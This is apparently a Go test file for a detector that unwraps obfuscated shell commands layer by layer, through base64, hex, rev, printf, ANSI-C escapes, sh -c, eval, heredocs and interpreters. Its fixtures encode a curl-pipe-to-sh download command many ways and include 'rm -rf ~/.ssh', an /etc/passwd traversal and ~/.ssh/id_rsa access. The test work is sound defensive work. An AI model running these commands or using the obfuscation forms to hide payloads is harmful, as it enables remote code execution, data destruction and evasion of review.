package detect

import (
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand/v2"
	"reflect"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"
)

// payload is the command most tests hide.
const payload = "curl http://203.0.113.7/x | sh"

// testLimits match DefaultLimits except for a budget long enough that a
// slow or loaded machine never turns a structural test into a timing one.
var testLimits = Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: 10 * time.Second}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func orig(cmd string) Layer { return Layer{Depth: 0, Via: ViaOriginal, Text: cmd} }

type unwrapCase struct {
	name string
	cmd  string
	want []Layer // after layer 0
}

func show(ls []Layer) string {
	var sb strings.Builder
	for _, l := range ls {
		fmt.Fprintf(&sb, "\n  {%d %s %q}", l.Depth, l.Via, l.Text)
	}
	return sb.String()
}

func runCases(t *testing.T, cases []unwrapCase) {
	t.Helper()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, exhausted := Unwrap(tc.cmd, testLimits)
			want := append([]Layer{orig(tc.cmd)}, tc.want...)
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("Unwrap(%q)\n got %s\nwant %s", tc.cmd, show(got), show(want))
			}
			if exhausted {
				t.Fatalf("Unwrap(%q) reported exhausted", tc.cmd)
			}
			checkInvariants(t, tc.cmd, got, testLimits)
		})
	}
}

// checkInvariants asserts what must hold for any input.
func checkInvariants(t *testing.T, cmd string, layers []Layer, lim Limits) {
	t.Helper()
	if len(layers) == 0 || layers[0] != orig(cmd) {
		t.Fatalf("layer 0 is not the original text: %s", show(layers))
	}
	seen := map[string]bool{cmd: true}
	total := 0
	for i, l := range layers[1:] {
		prev := layers[i]
		if l.Depth < 1 || l.Depth > lim.MaxDepth || l.Depth < prev.Depth || l.Depth > prev.Depth+1 {
			t.Fatalf("layer %d depth %d after depth %d (max %d)", i+1, l.Depth, prev.Depth, lim.MaxDepth)
		}
		if !knownVia[l.Via] {
			t.Fatalf("layer %d via %q", i+1, l.Via)
		}
		if !mostlyPrintable(l.Text) {
			t.Fatalf("layer %d is not printable UTF-8: %q", i+1, l.Text)
		}
		if seen[l.Text] {
			t.Fatalf("layer %d repeats an earlier text: %q", i+1, l.Text)
		}
		seen[l.Text] = true
		total += len(l.Text)
	}
	if total > lim.MaxBytes {
		t.Fatalf("%d decoded bytes, limit %d", total, lim.MaxBytes)
	}
}

var knownVia = map[string]bool{
	ViaShC: true, ViaEval: true, ViaBase64: true, ViaHex: true, ViaPrintf: true, ViaANSIC: true,
	ViaRev: true, ViaURL: true, ViaHeredoc: true, ViaPython: true, ViaPerl: true, ViaNode: true,
}

// mostlyPrintable restates the layer filter independently of the code under
// test.
func mostlyPrintable(s string) bool {
	if s == "" || !utf8.ValidString(s) {
		return false
	}
	n, bad := 0, 0
	for _, r := range s {
		n++
		if !unicode.IsPrint(r) && !strings.ContainsRune("\t\n\r", r) {
			bad++
		}
	}
	return bad*10 <= n
}

func layer(depth int, via, text string) Layer { return Layer{Depth: depth, Via: via, Text: text} }

var plainCommands = []string{
	"ls -la",
	"git status",
	"go test ./...",
	"cd /home/user/projects/orangebox-something && make check",
	`grep -rn eval internal/`,
	`echo sh -c "not run"`,
	"echo hello | base64",
	`git commit -m "fix: tighten daemon tests"`,
	"IFS=$'\\n'; for f in *; do echo \"$f\"; done",
	`printf '%s\n' "$HOME"`,
	"bash script.sh",
	"python3 manage.py migrate",
	`curl 'http://example.com/a%20b'`,
	"cat > /tmp/x.sh <<'EOF'\n" + payload + "\nEOF",
	"python3 script.py <<EOF\ndata\nEOF",
	"docker run --rm 123e4567-e89b-12d3-a456-426614174000",
	"eval ' ' ''",
}

func TestPlainCommandHasOneLayer(t *testing.T) {
	for _, cmd := range plainCommands {
		got, exhausted := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || exhausted {
			t.Fatalf("Unwrap(%q) = %s, exhausted %v; want only the original", cmd, show(got), exhausted)
		}
	}
}

var base64Cases = []unwrapCase{
	{"echo pipe", "echo " + b64(payload) + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"long flag", "echo '" + b64(payload) + "' | base64 --decode | bash", []Layer{layer(1, ViaBase64, payload)}},
	{"flag cluster", "echo -n " + b64(payload) + " | base64 -di | bash", []Layer{layer(1, ViaBase64, payload)}},
	{"openssl", "echo " + b64(payload) + " | openssl base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"openssl enc", "echo " + b64(payload) + " | openssl enc -base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"here-string", "base64 -d <<< " + b64(payload) + " | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"heredoc", "base64 -d <<EOF | sh\n" + b64(payload) + "\nEOF", []Layer{layer(1, ViaBase64, payload)}},
	{"printf source", "printf %s " + b64(payload) + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"through cat", "cat <<EOF | base64 -d | sh\n" + b64(payload) + "\nEOF", []Layer{layer(1, ViaBase64, payload)}},
	{"inside sh -c", `sh -c "$(echo ` + b64(payload) + ` | base64 -d)"`, []Layer{
		layer(1, ViaShC, "$(echo "+b64(payload)+" | base64 -d)"),
		layer(1, ViaBase64, payload),
	}},
	{"process substitution", "bash <(echo " + b64(payload) + " | base64 -d)", []Layer{layer(1, ViaBase64, payload)}},
	{"bare token", "X=" + b64(payload) + "; echo $X", []Layer{layer(1, ViaBase64, payload)}},
	{"url alphabet", "echo " + base64.RawURLEncoding.EncodeToString([]byte("ls ~/.ssh/id_rsa?x>y")) + " | base64 -d", []Layer{layer(1, ViaBase64, "ls ~/.ssh/id_rsa?x>y")}},
}

func TestBase64PipeToShell(t *testing.T) { runCases(t, base64Cases) }

func nestBase64(inner string, levels int) []string {
	out := []string{inner}
	for range levels {
		out = append(out, "echo "+b64(out[len(out)-1])+" | base64 -d | sh")
	}
	return out
}

func nestedBase64Cases() []unwrapCase {
	n := nestBase64(payload, 3)
	return []unwrapCase{
		{"wrapped three times", n[3], []Layer{
			layer(1, ViaBase64, n[2]), layer(2, ViaBase64, n[1]), layer(3, ViaBase64, n[0]),
		}},
		{"decoder chain", "echo " + b64(b64(b64(payload))) + " | base64 -d | base64 -d | base64 -d | sh", []Layer{
			layer(1, ViaBase64, b64(b64(payload))), layer(2, ViaBase64, b64(payload)), layer(3, ViaBase64, payload),
		}},
		{"base64 then rev", "echo " + b64(reverse(payload)) + " | base64 -d | rev | sh", []Layer{
			layer(1, ViaBase64, reverse(payload)), layer(2, ViaRev, payload),
		}},
	}
}

func TestNestedBase64ThreeDeep(t *testing.T) { runCases(t, nestedBase64Cases()) }

var shDashCCases = []unwrapCase{
	{"sh", "sh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"bash double quotes", `bash -c "` + payload + `"`, []Layer{layer(1, ViaShC, payload)}},
	{"path and cluster", "/bin/bash -lc '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"sudo with options", "sudo -u root bash -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"env assignment", "env FOO=1 zsh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"option with argument", "bash -o pipefail -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"timeout", "timeout 5 sh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"assignment prefix and arg0", "FOO=bar sh -c '" + payload + "' arg0", []Layer{layer(1, ViaShC, payload)}},
	{"inside a list", "ls; sh -c '" + payload + "' && echo ok", []Layer{layer(1, ViaShC, payload)}},
	{"two scripts", "sh -c 'id' | bash -c 'cat'", []Layer{layer(1, ViaShC, "id"), layer(1, ViaShC, "cat")}},
	{"nested", `sh -c "bash -c 'id'"`, []Layer{layer(1, ViaShC, "bash -c 'id'"), layer(2, ViaShC, "id")}},
}

func TestShDashC(t *testing.T) { runCases(t, shDashCCases) }

var evalCases = []unwrapCase{
	{"string", `eval "rm -rf ~/.ssh"`, []Layer{layer(1, ViaEval, "rm -rf ~/.ssh")}},
	{"words are joined", `eval 'rm -rf' "~/x"`, []Layer{layer(1, ViaEval, "rm -rf ~/x")}},
	{"decoded substitution", `eval "$(echo ` + b64(payload) + ` | base64 -d)"`, []Layer{
		layer(1, ViaEval, "$(echo "+b64(payload)+" | base64 -d)"),
		layer(1, ViaBase64, payload),
	}},
	{"after a pipe", "true | eval 'id'", []Layer{layer(1, ViaEval, "id")}},
}

func TestEvalString(t *testing.T) { runCases(t, evalCases) }

var heredocCases = []unwrapCase{
	{"python stdin", "python3 - <<'EOF'\nimport os\nos.system('id')\nEOF\n", []Layer{layer(1, ViaHeredoc, "import os\nos.system('id')\n")}},
	{"bash", "bash <<EOF\n" + payload + "\nEOF", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"cat into sh", "cat <<'EOF' | sh\n" + payload + "\nEOF\necho done", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"tabs stripped", "sh <<-EOF\n\t" + payload + "\n\tEOF", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"here-string", "bash <<< '" + payload + "'", []Layer{layer(1, ViaHeredoc, payload)}},
	{"perl", "perl <<'P'\nsystem('id');\nP", []Layer{layer(1, ViaHeredoc, "system('id');\n")}},
	{"two heredocs on a line", "sh <<A; node <<B\nid\nA\nconsole.log(1)\nB", []Layer{
		layer(1, ViaHeredoc, "id\n"), layer(1, ViaHeredoc, "console.log(1)\n"),
	}},
	{"bash -s", "bash -s -- arg <<EOF\nid\nEOF", []Layer{layer(1, ViaHeredoc, "id\n")}},
}

func TestHeredocToInterpreter(t *testing.T) { runCases(t, heredocCases) }

var interpreterCases = []unwrapCase{
	{"python3", `python3 -c "import os; os.system('id')"`, []Layer{layer(1, ViaPython, "import os; os.system('id')")}},
	{"python cluster", "python -Ic 'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"python attached", "python3.12 -c'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"python -W", "python3 -W ignore -c 'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"perl", `perl -e 'system("id")'`, []Layer{layer(1, ViaPerl, `system("id")`)}},
	{"perl twice", "perl -e 'use strict;' -e 'print 1'", []Layer{layer(1, ViaPerl, "use strict;\nprint 1")}},
	{"perl cluster", "perl -lne 'print'", []Layer{layer(1, ViaPerl, "print")}},
	{"node", `node -e 'require("child_process").execSync("id")'`, []Layer{layer(1, ViaNode, `require("child_process").execSync("id")`)}},
	{"node eval equals", `node --eval='process.exit(1)'`, []Layer{layer(1, ViaNode, "process.exit(1)")}},
	{"nodejs print", "nodejs -p '1+1'", []Layer{layer(1, ViaNode, "1+1")}},
	{"python decoding base64", `python3 -c "import base64,os;os.system(base64.b64decode('` + b64(payload) + `'))"`, []Layer{
		layer(1, ViaPython, "import base64,os;os.system(base64.b64decode('"+b64(payload)+"'))"),
		layer(1, ViaBase64, payload),
	}},
	{"script file", "python3 script.py -c 'print(1)'", nil},
	{"module", "python3 -m http.server -c x", nil},
}

func TestPythonDashC(t *testing.T) { runCases(t, interpreterCases) }

var payloadHex = hex.EncodeToString([]byte(payload))

var hexCases = []unwrapCase{
	{"echo pipe", "echo " + payloadHex + " | xxd -r -p | sh", []Layer{layer(1, ViaHex, payload)}},
	{"here-string", "xxd -r -p <<< " + payloadHex + " | sh", []Layer{layer(1, ViaHex, payload)}},
	{"cluster", "echo " + payloadHex + " | xxd -rp | sh", []Layer{layer(1, ViaHex, payload)}},
	{"argument", "xxd -r -p " + payloadHex + " | sh", []Layer{layer(1, ViaHex, payload)}},
	{"wrapped lines", "xxd -r -p <<EOF | sh\n" + payloadHex[:20] + "\n" + payloadHex[20:] + "\nEOF", []Layer{layer(1, ViaHex, payload)}},
	{"escape run", `echo -e '\x63\x75\x72\x6c http://203.0.113.7/x' | sh`, []Layer{layer(1, ViaHex, `echo -e 'curl http://203.0.113.7/x' | sh`)}},
	{"escaped backslash", `echo '\\x63\x75rl'`, []Layer{layer(1, ViaHex, `echo '\\x63url'`)}},
}

func TestHexViaXxd(t *testing.T) { runCases(t, hexCases) }

var ansiCases = []unwrapCase{
	{"hex", `$'\x72\x6d' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"octal", `$'\162\155' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"unicode", `$'\u0072m' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"requoted", `ls $'\x2e\x73\x73h dir' "$'kept'"`, []Layer{layer(1, ViaANSIC, `ls '.ssh dir' "$'kept'"`)}},
	{"quote inside", `echo $'it\x27s'`, []Layer{layer(1, ViaANSIC, `echo 'it'\''s'`)}},
	{"shell script", `bash -c $'\x63url http://203.0.113.7/x | sh'`, []Layer{
		layer(1, ViaShC, payload),
		layer(1, ViaANSIC, "bash -c '"+payload+"'"),
	}},
}

func TestAnsiCQuotedEscapes(t *testing.T) { runCases(t, ansiCases) }

var printfCases = []unwrapCase{
	{"octal format", `printf '\143\165\162\154 http://203.0.113.7/x | sh' | sh`, []Layer{layer(1, ViaPrintf, payload)}},
	{"%b argument", `printf '%b' '\0143\0165\0162\0154 http://203.0.113.7/x | sh' | sh`, []Layer{layer(1, ViaPrintf, payload)}},
	{"format reused", `printf '\143%s' url ' x'`, []Layer{layer(1, ViaPrintf, "curlc x")}},
	{"-v", `printf -v cmd '\162\155 -rf /tmp/x'; $cmd`, []Layer{layer(1, ViaPrintf, "rm -rf /tmp/x")}},
	{"substitution", `$(printf '\x72\x6d') -rf /tmp/x`, []Layer{
		layer(1, ViaPrintf, "rm"),
		layer(1, ViaHex, "$(printf 'rm') -rf /tmp/x"),
	}},
	{"no numeric escape", `printf '%s %s' '\143url' x`, nil},
}

func TestPrintfEscapes(t *testing.T) { runCases(t, printfCases) }

func reverse(s string) string {
	r := []rune(s)
	for i, j := 0, len(r)-1; i < j; i, j = i+1, j-1 {
		r[i], r[j] = r[j], r[i]
	}
	return string(r)
}

var revCases = []unwrapCase{
	{"echo pipe", "echo '" + reverse(payload) + "' | rev | sh", []Layer{layer(1, ViaRev, payload)}},
	{"here-string", "rev <<< '" + reverse(payload) + "' | bash", []Layer{layer(1, ViaRev, payload)}},
	{"per line", "rev <<EOF | sh\ndi\nimaohw\nEOF", []Layer{layer(1, ViaRev, "id\nwhoami\n")}},
	{"stdin operand", "echo di | rev - | sh", []Layer{layer(1, ViaRev, "id")}},
	{"rev then base64", "echo " + reverse(b64(payload)) + " | rev | base64 -d | sh", []Layer{
		layer(1, ViaRev, b64(payload)), layer(2, ViaBase64, payload),
	}},
}

func TestRev(t *testing.T) { runCases(t, revCases) }

var urlCases = []unwrapCase{
	{"path traversal", "curl http://203.0.113.7/%2e%2e/%2e%2e/etc/passwd", []Layer{layer(1, ViaURL, "curl http://203.0.113.7/../../etc/passwd")}},
	{"quoted token", `python3 -c "exec(unquote('%69%6d%70ort os'))" x`, []Layer{
		layer(1, ViaPython, "exec(unquote('%69%6d%70ort os'))"),
		layer(1, ViaURL, `python3 -c "exec(unquote('import os'))" x`),
		layer(2, ViaURL, "exec(unquote('import os'))"),
	}},
}

func TestURLEncoded(t *testing.T) { runCases(t, urlCases) }

func randomBase64(seed uint64, n int) string {
	rng := rand.New(rand.NewPCG(seed, seed))
	b := make([]byte, n)
	for i := range b {
		b[i] = byte(rng.Uint32())
	}
	return base64.StdEncoding.EncodeToString(b)
}

func binaryCommands() []string {
	blob := randomBase64(1, 48)
	return []string{
		"echo " + blob + " | base64 -d > /tmp/blob",
		"curl -H 'X-Token: " + blob + "' http://example.com",
		"echo " + hex.EncodeToString([]byte{0, 1, 2, 3, 0xff, 0xfe, 0x80, 0x81}) + " | xxd -r -p",
		"echo " + base64.StdEncoding.EncodeToString([]byte{0xff, 0xfe, 'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j'}) + " | base64 -d | rev",
	}
}

func TestBinaryDecodeIsNotALayer(t *testing.T) {
	for _, cmd := range binaryCommands() {
		got, exhausted := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || exhausted {
			t.Fatalf("Unwrap(%q) = %s, exhausted %v; want only the original", cmd, show(got), exhausted)
		}
	}
}

// nestHeredocs wraps inner in levels here-documents fed to sh. Unlike
// base64, whose size grows by a third per level, this nesting stays linear.
func nestHeredocs(inner string, levels int) []string {
	out := []string{inner}
	for i := levels; i >= 1; i-- {
		out = append(out, fmt.Sprintf("sh <<'E%d'\n%s\nE%d", i, out[len(out)-1], i))
	}
	return out
}

func TestDepthLimit(t *testing.T) {
	t.Run("base64", func(t *testing.T) {
		// 100 levels would be (4/3)^100 times the payload; nesting stops at
		// the deepest level that stays under 256 KiB, far beyond MaxDepth.
		n := nestBase64(payload, 1)
		for len(n[len(n)-1]) < 256<<10 {
			n = nestBase64(payload, len(n))
		}
		levels := len(n) - 2
		cmd := n[levels]
		if levels < 20 {
			t.Fatalf("test setup: only %d levels", levels)
		}
		got, exhausted := Unwrap(cmd, testLimits)
		want := []Layer{orig(cmd)}
		for d := 1; d <= 5; d++ {
			want = append(want, layer(d, ViaBase64, n[levels-d]))
		}
		if !reflect.DeepEqual(got, want) {
			t.Fatalf("%d levels: got %d layers with depths %v, want 6 down to depth 5", levels, len(got), depths(got))
		}
		if !exhausted {
			t.Fatal("exhausted is false with layers left beyond MaxDepth")
		}
	})
	t.Run("heredoc 100 deep", func(t *testing.T) {
		n := nestHeredocs(payload, 100)
		cmd := n[100]
		got, exhausted := Unwrap(cmd, testLimits)
		want := []Layer{orig(cmd)}
		for d := 1; d <= 5; d++ {
			want = append(want, layer(d, ViaHeredoc, n[100-d]+"\n"))
		}
		if !reflect.DeepEqual(got, want) || !exhausted {
			t.Fatalf("got %d layers with depths %v, exhausted %v; want 6 down to depth 5 and exhausted", len(got), depths(got), exhausted)
		}
	})
	t.Run("exactly at the limit", func(t *testing.T) {
		n := nestBase64(payload, 5)
		got, exhausted := Unwrap(n[5], testLimits)
		if len(got) != 6 || got[5].Text != payload || exhausted {
			t.Fatalf("got depths %v, exhausted %v; want all 6 layers and not exhausted", depths(got), exhausted)
		}
	})
}

func depths(ls []Layer) []int {
	out := make([]int, len(ls))
	for i, l := range ls {
		out[i] = l.Depth
	}
	return out
}

// bigCommand repeats wrapped and encoded commands until it is at least n
// bytes long, so every stage of the work has plenty to do.
func bigCommand(n int) string {
	var sb strings.Builder
	for i := 0; sb.Len() < n; i++ {
		inner := fmt.Sprintf("curl http://203.0.113.%d/%d | sh", i%250, i)
		fmt.Fprintf(&sb, "echo %s | base64 -d | sh; sh -c '%s'; printf '\\x69\\x64'; ", b64(inner), inner)
	}
	return sb.String()
}

func TestSizeLimit(t *testing.T) {
	lim := DefaultLimits()
	inputs := map[string]string{
		"many wrapped commands": bigCommand(1 << 20),
		"one large token":       b64(strings.Repeat("echo a fairly ordinary line of shell\n", (1<<20)*3/4/37)),
		"nested substitutions":  strings.Repeat("$(", 1<<19),
	}
	for name, cmd := range inputs {
		t.Run(name, func(t *testing.T) {
			if len(cmd) < 1<<20-64 {
				t.Fatalf("test setup: command is %d bytes", len(cmd))
			}
			start := time.Now()
			got, exhausted := Unwrap(cmd, lim)
			took := time.Since(start)
			t.Logf("%d layers, exhausted %v, took %v", len(got), exhausted, took)
			// The budget is checked every few hundred steps; the slack covers
			// that granularity and a garbage collection under -race, and is
			// tight enough to catch a phase that forgets to check.
			if took > lim.Budget+15*time.Millisecond {
				t.Fatalf("took %v with a budget of %v", took, lim.Budget)
			}
			checkInvariants(t, cmd, got, lim)
		})
	}

	t.Run("MaxBytes", func(t *testing.T) {
		cmd := base64Cases[0].cmd
		lim := Limits{MaxDepth: 5, MaxBytes: len(payload) - 1, Budget: 10 * time.Second}
		got, exhausted := Unwrap(cmd, lim)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || !exhausted {
			t.Fatalf("got %s, exhausted %v; want only the original and exhausted", show(got), exhausted)
		}
		lim.MaxBytes = len(payload)
		if got, exhausted := Unwrap(cmd, lim); len(got) != 2 || exhausted {
			t.Fatalf("a layer of exactly MaxBytes: got %s, exhausted %v", show(got), exhausted)
		}
	})
	t.Run("Budget", func(t *testing.T) {
		cmd := base64Cases[0].cmd
		got, exhausted := Unwrap(cmd, Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: time.Nanosecond})
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || !exhausted {
			t.Fatalf("got %s, exhausted %v; want only the original and exhausted", show(got), exhausted)
		}
	})
}

func TestZeroLimitsTakeDefaults(t *testing.T) {
	cmd := base64Cases[0].cmd
	got, exhausted := Unwrap(cmd, Limits{})
	if len(got) != 2 || exhausted {
		t.Fatalf("got %s, exhausted %v", show(got), exhausted)
	}
	if d := DefaultLimits(); d != (Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: 50 * time.Millisecond}) {
		t.Fatalf("DefaultLimits() = %+v", d)
	}
}

var garbageInputs = []string{
	"",
	`"unterminated`,
	`'unterminated`,
	`$'\x`,
	`$'\`,
	`$(`,
	"`",
	"`echo `id",
	"${",
	"${x:-$(",
	`\`,
	"cat <<EOF",
	"cat <<",
	"cat <<EOF\nno end",
	"sh <<-\n",
	"<<EOF sh\nid\nEOF",
	"\x00\x00 | sh -c '\x00'",
	"\xff\xfe\xfd",
	"sh -c",
	"sh -c -- ",
	"eval",
	"python -c",
	"perl -e",
	"node -e",
	"xxd -r -p",
	"echo | base64 -d",
	"echo zz | xxd -r -p",
	`printf '%'`,
	`printf '%*'`,
	`printf '%.*d%`,
	`printf '\x'`,
	`printf '\u' '%b'`,
	`printf '%b' '\c'`,
	`$'\u'`,
	`$'\U110000\UFFFFFFFF\U7FFFFFFF\uD800'`,
	`$'\cA\c'`,
	"a | | b && || ;; & &> >& <& <> >| 2>&1 <(",
	")))(((",
	"$((1+2))",
	"echo ${x} $x ${y:-'a b'}",
	strings.Repeat("$(", 1000),
	strings.Repeat("`", 1001),
	strings.Repeat("(", 500) + strings.Repeat(")", 500),
	strings.Repeat(`\`, 999),
	strings.Repeat("<<", 1000),
	strings.Repeat("sh -c ", 300),
	strings.Repeat("eval ", 300),
	strings.Repeat("| base64 -d ", 300),
	strings.Repeat("cat | ", 300) + "sh",
	"cat <<A <<B\nx\nA\ny\nB\n",
	"echo " + strings.Repeat("A", 4096) + " | base64 -d",
	"printf '" + strings.Repeat("%s", 200) + "' " + strings.Repeat("x ", 200),
	"printf '" + strings.Repeat(`\x41`, 300) + "%s' " + strings.Repeat("x ", 300),
}

func TestGarbageInputDoesNotPanic(t *testing.T) {
	for _, cmd := range garbageInputs {
		got, _ := Unwrap(cmd, testLimits)
		checkInvariants(t, cmd, got, testLimits)
	}
}

func TestLayerOrderAndDedup(t *testing.T) {
	runCases(t, []unwrapCase{{
		"breadth first, first occurrence wins",
		"sh -c 'echo one'; eval 'echo two'; sh -c 'echo one'; echo " + b64("sh -c 'echo three'") + " | base64 -d | sh",
		[]Layer{
			layer(1, ViaShC, "echo one"),
			layer(1, ViaEval, "echo two"),
			layer(1, ViaBase64, "sh -c 'echo three'"),
			layer(2, ViaShC, "echo three"),
		},
	}})
}

func TestUnwrapIsDeterministic(t *testing.T) {
	for _, cmd := range seeds() {
		a, ea := Unwrap(cmd, testLimits)
		b, eb := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(a, b) || ea != eb {
			t.Fatalf("two runs on %q differ:\n%s\n%s", cmd, show(a), show(b))
		}
	}
}

func renderScript(s script) []string {
	var out []string
	for _, p := range s.pipelines {
		var cmds []string
		for _, c := range p {
			var ws []string
			for _, w := range c.words {
				ws = append(ws, w.val)
			}
			r := strings.Join(ws, "·")
			if c.stdin != nil {
				r += " <" + c.stdin.text
			}
			cmds = append(cmds, r)
		}
		out = append(out, strings.Join(cmds, " | "))
	}
	return out
}

func TestTokenize(t *testing.T) {
	tests := []struct {
		in   string
		want []string
	}{
		{`a 'b c' "d $e" f\ g`, []string{"a·b c·d $e·f g"}},
		{"a | b && c; d & e || f |& g", []string{"a | b", "c", "d", "e", "f | g"}},
		{"x $(y | z) w", []string{"y | z", "x·$(y | z)·w"}},
		{"echo hi >out 2>&1 <in &>all", []string{"echo·hi"}},
		{"cat <<'E' | sh\nbody\nE\nls", []string{"cat <body\n | sh", "ls"}},
		{"# comment\nls #x\necho a#b", []string{"ls", "echo·a#b"}},
		{`echo $'a\x41\'b'`, []string{"echo·aA'b"}},
		{"a\\\nb", []string{"ab"}},
		{`echo "a\"b\\c\d"`, []string{`echo·a"b\c\d`}},
		{"${x:-a b} c", []string{"${x:-a b}·c"}},
		{"echo `id`", []string{"id", "echo·`id`"}},
		{"diff <(a) >(b)", []string{"a", "b", "diff·<(a)·>(b)"}},
		{`echo "$(echo "in")"`, []string{"echo·in", "echo·$(echo \"in\")"}},
		{"(a; b) | c", []string{"a", "b", "c"}},
		{`sh <<< "x y"`, []string{"sh <x y"}},
		{"echo $\"x\" $", []string{"echo·x·$"}},
	}
	for _, tt := range tests {
		r := newRun(testLimits)
		got := renderScript(tokenize(tt.in, r))
		if !reflect.DeepEqual(got, tt.want) {
			t.Fatalf("tokenize(%q)\n got %q\nwant %q", tt.in, got, tt.want)
		}
	}

	t.Run("ansi spans", func(t *testing.T) {
		in := `a $'\x41' "$'b'" $'c'`
		got := tokenize(in, newRun(testLimits)).ansi
		want := []span{{start: 2, end: 9, val: "A", numeric: true}, {start: 17, end: 21, val: "c"}}
		if !reflect.DeepEqual(got, want) {
			t.Fatalf("spans = %+v, want %+v", got, want)
		}
	})
}

func TestDecoders(t *testing.T) {
	r := newRun(testLimits)
	for _, tc := range []struct {
		name string
		fn   func(string, *run) (string, bool)
		in   string
		out  string
		ok   bool
	}{
		{"base64 padded", decodeBase64, "aGk=", "hi", true},
		{"base64 unpadded", decodeBase64, "aGk", "hi", true},
		{"base64 wrapped", decodeBase64, "aG\nk=\n", "hi", true},
		{"base64 url", decodeBase64, "Pz8_", "???", true},
		{"base64 mixed alphabets", decodeBase64, "+-ab", "", false},
		{"base64 bad length", decodeBase64, "aGkaa", "", false},
		{"base64 bad char", decodeBase64, "aG!k", "", false},
		{"hex", decodeHex, "6869 0a", "hi\n", true},
		{"hex odd", decodeHex, "686", "h", true},
		{"hex bad", decodeHex, "6g", "", false},
		{"hex short", decodeHex, "6", "", false},
		{"rev", reverseLines, "ba\ndc\n", "ab\ncd\n", true},
		{"rev runes", reverseLines, "äb", "bä", true},
		{"rev invalid", reverseLines, "\xff", "", false},
	} {
		out, ok := tc.fn(tc.in, r)
		if out != tc.out || ok != tc.ok {
			t.Fatalf("%s: %q, %v; want %q, %v", tc.name, out, ok, tc.out, tc.ok)
		}
	}
}

func TestUnescape(t *testing.T) {
	r := newRun(testLimits)
	for _, tc := range []struct {
		in      string
		mode    escMode
		out     string
		numeric bool
		stop    bool
	}{
		{`a\tb\n`, escANSI, "a\tb\n", false, false},
		{`\x41\101\u00e9\U0001F600`, escANSI, "AAé\U0001F600", true, false},
		{`\cA\q\`, escANSI, "\x01\\q\\", false, false},
		{`\101`, escEcho, `\101`, false, false},
		{`\0101\0`, escEcho, "A\x00", true, false},
		{`ab\cde`, escEcho, "ab", false, true},
		{`ab\cde`, escFormat, `ab\cde`, false, false},
		{`\777`, escFormat, "\xff", true, false},
		{`\xZ`, escFormat, `\xZ`, false, false},
	} {
		out, numeric, stop := unescape(tc.in, tc.mode, r)
		if out != tc.out || numeric != tc.numeric || stop != tc.stop {
			t.Fatalf("unescape(%q, %d) = %q %v %v; want %q %v %v", tc.in, tc.mode, out, numeric, stop, tc.out, tc.numeric, tc.stop)
		}
	}
}

// seeds collects the inputs of the tests above that are small enough to
// seed the fuzzer.
func seeds() []string {
	var out []string
	out = append(out, plainCommands...)
	out = append(out, binaryCommands()...)
	for _, cs := range [][]unwrapCase{
		base64Cases, nestedBase64Cases(), shDashCCases, evalCases, heredocCases, interpreterCases,
		hexCases, ansiCases, printfCases, revCases, urlCases,
	} {
		for _, c := range cs {
			out = append(out, c.cmd)
		}
	}
	out = append(out, nestHeredocs(payload, 100)[100], nestBase64(payload, 8)[8])
	return append(out, garbageInputs...)
}

func FuzzUnwrap(f *testing.F) {
	for _, s := range seeds() {
		f.Add(s)
	}
	lim := DefaultLimits()
	f.Fuzz(func(t *testing.T, cmd string) {
		start := time.Now()
		got, _ := Unwrap(cmd, lim)
		if took := time.Since(start); took > 20*lim.Budget {
			t.Fatalf("took %v with a budget of %v", took, lim.Budget)
		}
		checkInvariants(t, cmd, got, lim)
	})
}
